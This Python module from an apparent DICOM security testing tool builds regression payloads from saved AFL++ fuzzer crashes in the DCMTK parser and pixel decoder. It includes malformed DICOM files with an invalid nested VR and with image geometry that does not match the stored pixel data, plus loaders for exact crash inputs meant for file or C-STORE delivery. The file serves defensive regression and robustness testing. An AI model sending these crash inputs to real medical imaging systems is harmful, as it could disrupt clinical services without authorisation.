# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

# =============================================================================
# Fuzzer Regression Attacks - saved AFL findings worth replaying deterministically
# =============================================================================

class FuzzerRegressionAttacks:
    """
    Product/target-specific regression payloads distilled from saved AFL inputs.

    These are not public CVE claims. They preserve the bug shape found by a
    grey-box run as compact, deterministic Part 10 DICOM files that can be used
    by DAST/replay tooling or as regression seeds.
    """

    # Explicit-VR element encoders — shared implementations live in
    # c_scare.wire; aliased here so existing call sites stay untouched.
    _ui = staticmethod(wire.ui)
    _cs = staticmethod(wire.cs)
    _lo = staticmethod(wire.lo)
    _pn = staticmethod(wire.pn)
    _us = staticmethod(wire.us)
    _ob = staticmethod(wire.ob)
    _sq = staticmethod(wire.sq)
    _item = staticmethod(wire.item)

    @staticmethod
    def _file(dataset: bytes, sop_class_uid: str = SECONDARY_CAPTURE_SOP_CLASS_UID) -> bytes:
        df = DicomFile()
        df.set_meta(
            sop_class_uid=sop_class_uid,
            sop_instance_uid='1.2.826.0.1.3680043.10.543.1',
            transfer_syntax='1.2.840.10008.1.2.1',
            implementation_version='C-SCARE-AFL',
        )
        df.dataset = dataset
        return df.encode()

    @classmethod
    def dcmtk_shared_functional_groups_path_vr(cls) -> AttackResult:
        """SharedFunctionalGroupsSequence path element with an invalid nested VR.

        Distilled from AFL++ crashes where nested path lookup into
        SharedFunctionalGroupsSequence caused
        DCMTK DcmPathProcessor crashed while traversing malformed nested SQ data.
        """
        pixel_measures = cls._sq(0x0028, 0x9110, cls._item(
            cls._lo(0x0018, 0x0050, '1.5') +
            cls._lo(0x0028, 0x0030, '0.6\\0.6')
        ))
        # (0028,9132) Frame VOI LUT Sequence encoded with an invalid VR and
        # four-byte length field, matching the AFL-discovered crash family.
        invalid_frame_voi = struct.pack('<HH2sHI', 0x0028, 0x9132, b'ZI', 0, 0)
        shared_item = cls._item(pixel_measures + invalid_frame_voi)
        dataset = b''.join([
            cls._ui(0x0008, 0x0016, SECONDARY_CAPTURE_SOP_CLASS_UID),
            cls._ui(0x0008, 0x0018, '1.2.826.0.1.3680043.10.543.2'),
            cls._cs(0x0008, 0x0060, 'OT'),
            cls._pn(0x0010, 0x0010, 'Struct^Seed'),
            cls._lo(0x0010, 0x0020, 'DCMTK-PATH-AFL'),
            cls._us(0x0028, 0x0002, 1),
            cls._cs(0x0028, 0x0004, 'MONOCHROME2'),
            cls._us(0x0028, 0x0010, 2),
            cls._us(0x0028, 0x0011, 2),
            cls._us(0x0028, 0x0100, 8),
            cls._us(0x0028, 0x0101, 8),
            cls._us(0x0028, 0x0102, 7),
            cls._us(0x0028, 0x0103, 0),
            cls._sq(0x5200, 0x9229, shared_item),
            cls._ob(0x7FE0, 0x0010, b'\x00\x40\x80\xff'),
        ])
        return AttackResult(
            name='dcmtk_shared_functional_groups_invalid_vr',
            category='fuzzer_regression',
            payload=cls._file(dataset),
            description='DCMTK path regression: invalid VR under SharedFunctionalGroupsSequence path data',
            expected_behavior='DCMTK path traversal should reject malformed nested sequence data without crashing',
            metadata={
                'source': 'AFL++ DCMTK parser saved crash',
                'target': 'dcmtk-parser',
                'bug_class': 'nested-sequence-path-invalid-vr',
                'target_func': 'DcmPathProcessor::findOrCreatePath / DcmTreeNode::readValues',
                'target_field': '(5200,9229) Shared Functional Groups Sequence / (0028,9132) Frame VOI LUT Sequence',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_path_afl_saved_crash(cls) -> AttackResult:
        return AttackResult(
            name='dcmtk_path_afl_saved_shared_functional_groups_crash',
            category='fuzzer_regression',
            payload=attacks_data.load_b64z_payload('dcmtk_path_afl_crash'),
            description='Exact saved AFL++ DCMTK parser crash input for SharedFunctionalGroupsSequence path traversal',
            expected_behavior='DICOM parser should reject malformed nested sequence/path data without a signal',
            metadata={
                'source': 'AFL++ DCMTK parser saved crash',
                'target': 'dcmtk-parser',
                'sha256': 'CF63D58034F3D01F45BDB3438FEB706AD3E45704D069F022C2CAA8BDDD2F7768',
                'bug_class': 'nested-sequence-path-invalid-vr',
                'target_func': 'DcmPathProcessor::findOrCreatePath / DcmTreeNode::readValues',
                'target_field': '(5200,9229) Shared Functional Groups Sequence',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_ybr_undersized_rows_overflow(cls) -> AttackResult:
        """YBR_FULL planar image with huge Rows and undersized Pixel Data."""
        dataset = b''.join([
            cls._ui(0x0008, 0x0016, SECONDARY_CAPTURE_SOP_CLASS_UID),
            cls._ui(0x0008, 0x0018, '1.2.826.0.1.3680043.10.543.3'),
            cls._cs(0x0008, 0x0060, 'OT'),
            cls._pn(0x0010, 0x0010, 'Phase1^Pixel'),
            cls._lo(0x0010, 0x0020, 'DCMTK-VOL-AFL'),
            cls._us(0x0028, 0x0002, 3),
            cls._cs(0x0028, 0x0004, 'YBR_FULL'),
            cls._us(0x0028, 0x0006, 1),
            cls._us(0x0028, 0x0010, 36672),
            cls._us(0x0028, 0x0011, 64),
            cls._us(0x0028, 0x0100, 8),
            cls._us(0x0028, 0x0101, 8),
            cls._us(0x0028, 0x0102, 7),
            cls._us(0x0028, 0x0103, 0),
            cls._ob(0x7FE0, 0x0010, b'\x00' * 96),
        ])
        return AttackResult(
            name='dcmtk_ybr_undersized_rows_overflow',
            category='fuzzer_regression',
            payload=cls._file(dataset),
            description='DCMTK pixel regression: YBR_FULL image declares huge Rows with only 96 bytes of Pixel Data',
            expected_behavior='Image decode path should validate declared geometry against stored pixel data without crashing',
            metadata={
                'source': 'AFL++ DCMTK pixel-decode saved crash',
                'target': 'dcmtk-pixel',
                'bug_class': 'geometry-vs-pixeldata-mismatch',
                'target_field': '(0028,0010) Rows / (7FE0,0010) Pixel Data',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_ybr_afl_saved_crash(cls) -> AttackResult:
        return AttackResult(
            name='dcmtk_ybr_afl_saved_ybr_rows_overflow_crash',
            category='fuzzer_regression',
            payload=attacks_data.load_b64z_payload('dcmtk_ybr_afl_crash'),
            description='Exact saved AFL++ DCMTK pixel-decode crash input for YBR_FULL undersized Pixel Data with huge Rows',
            expected_behavior='DICOM image loader should validate geometry against stored pixel data without a signal',
            metadata={
                'source': 'AFL++ DCMTK pixel-decode saved crash',
                'target': 'dcmtk-pixel',
                'sha256': 'C19126C54D790DA74B4B81DD02EFB4407A894F2CB00999C57A91D4E09A82744F',
                'bug_class': 'geometry-vs-pixeldata-mismatch',
                'target_field': '(0028,0010) Rows / (7FE0,0010) Pixel Data',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def verified_20260728_afl_findings(cls) -> Generator[AttackResult, None, None]:
        bundle = attacks_data.load_b64z_payload('verified_20260728_afl_bundle')
        offset = 0
        for item in attacks_data.load_json_manifest('verified_20260728_afl_manifest'):
            size = int(item['size_bytes'])
            payload = bundle[offset:offset + size]
            offset += size
            metadata = dict(item)
            metadata.update({
                'verified_batch': 'verified-fuzzing-results-20260728',
                'source': 'verified-fuzzing-results-20260728',
                'delivery_hint': 'file',
            })
            yield AttackResult(
                name=str(item['name']),
                category='fuzzer_regression',
                payload=payload,
                description=(
                    f"Exact verified AFL++ {item['target']} {item['kind']} "
                    f"artifact {item['verified_id']} from "
                    "verified-fuzzing-results-20260728"
                ),
                expected_behavior=(
                    f"{item['target']} and C-STORE delivery should handle the "
                    "saved finding input without reproducing the verified fault"
                ),
                metadata=metadata,
            )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        yield cls.dcmtk_path_afl_saved_crash()
        yield cls.dcmtk_ybr_afl_saved_crash()
        yield from cls.verified_20260728_afl_findings()
        yield cls.dcmtk_shared_functional_groups_path_vr()
        yield cls.dcmtk_ybr_undersized_rows_overflow()
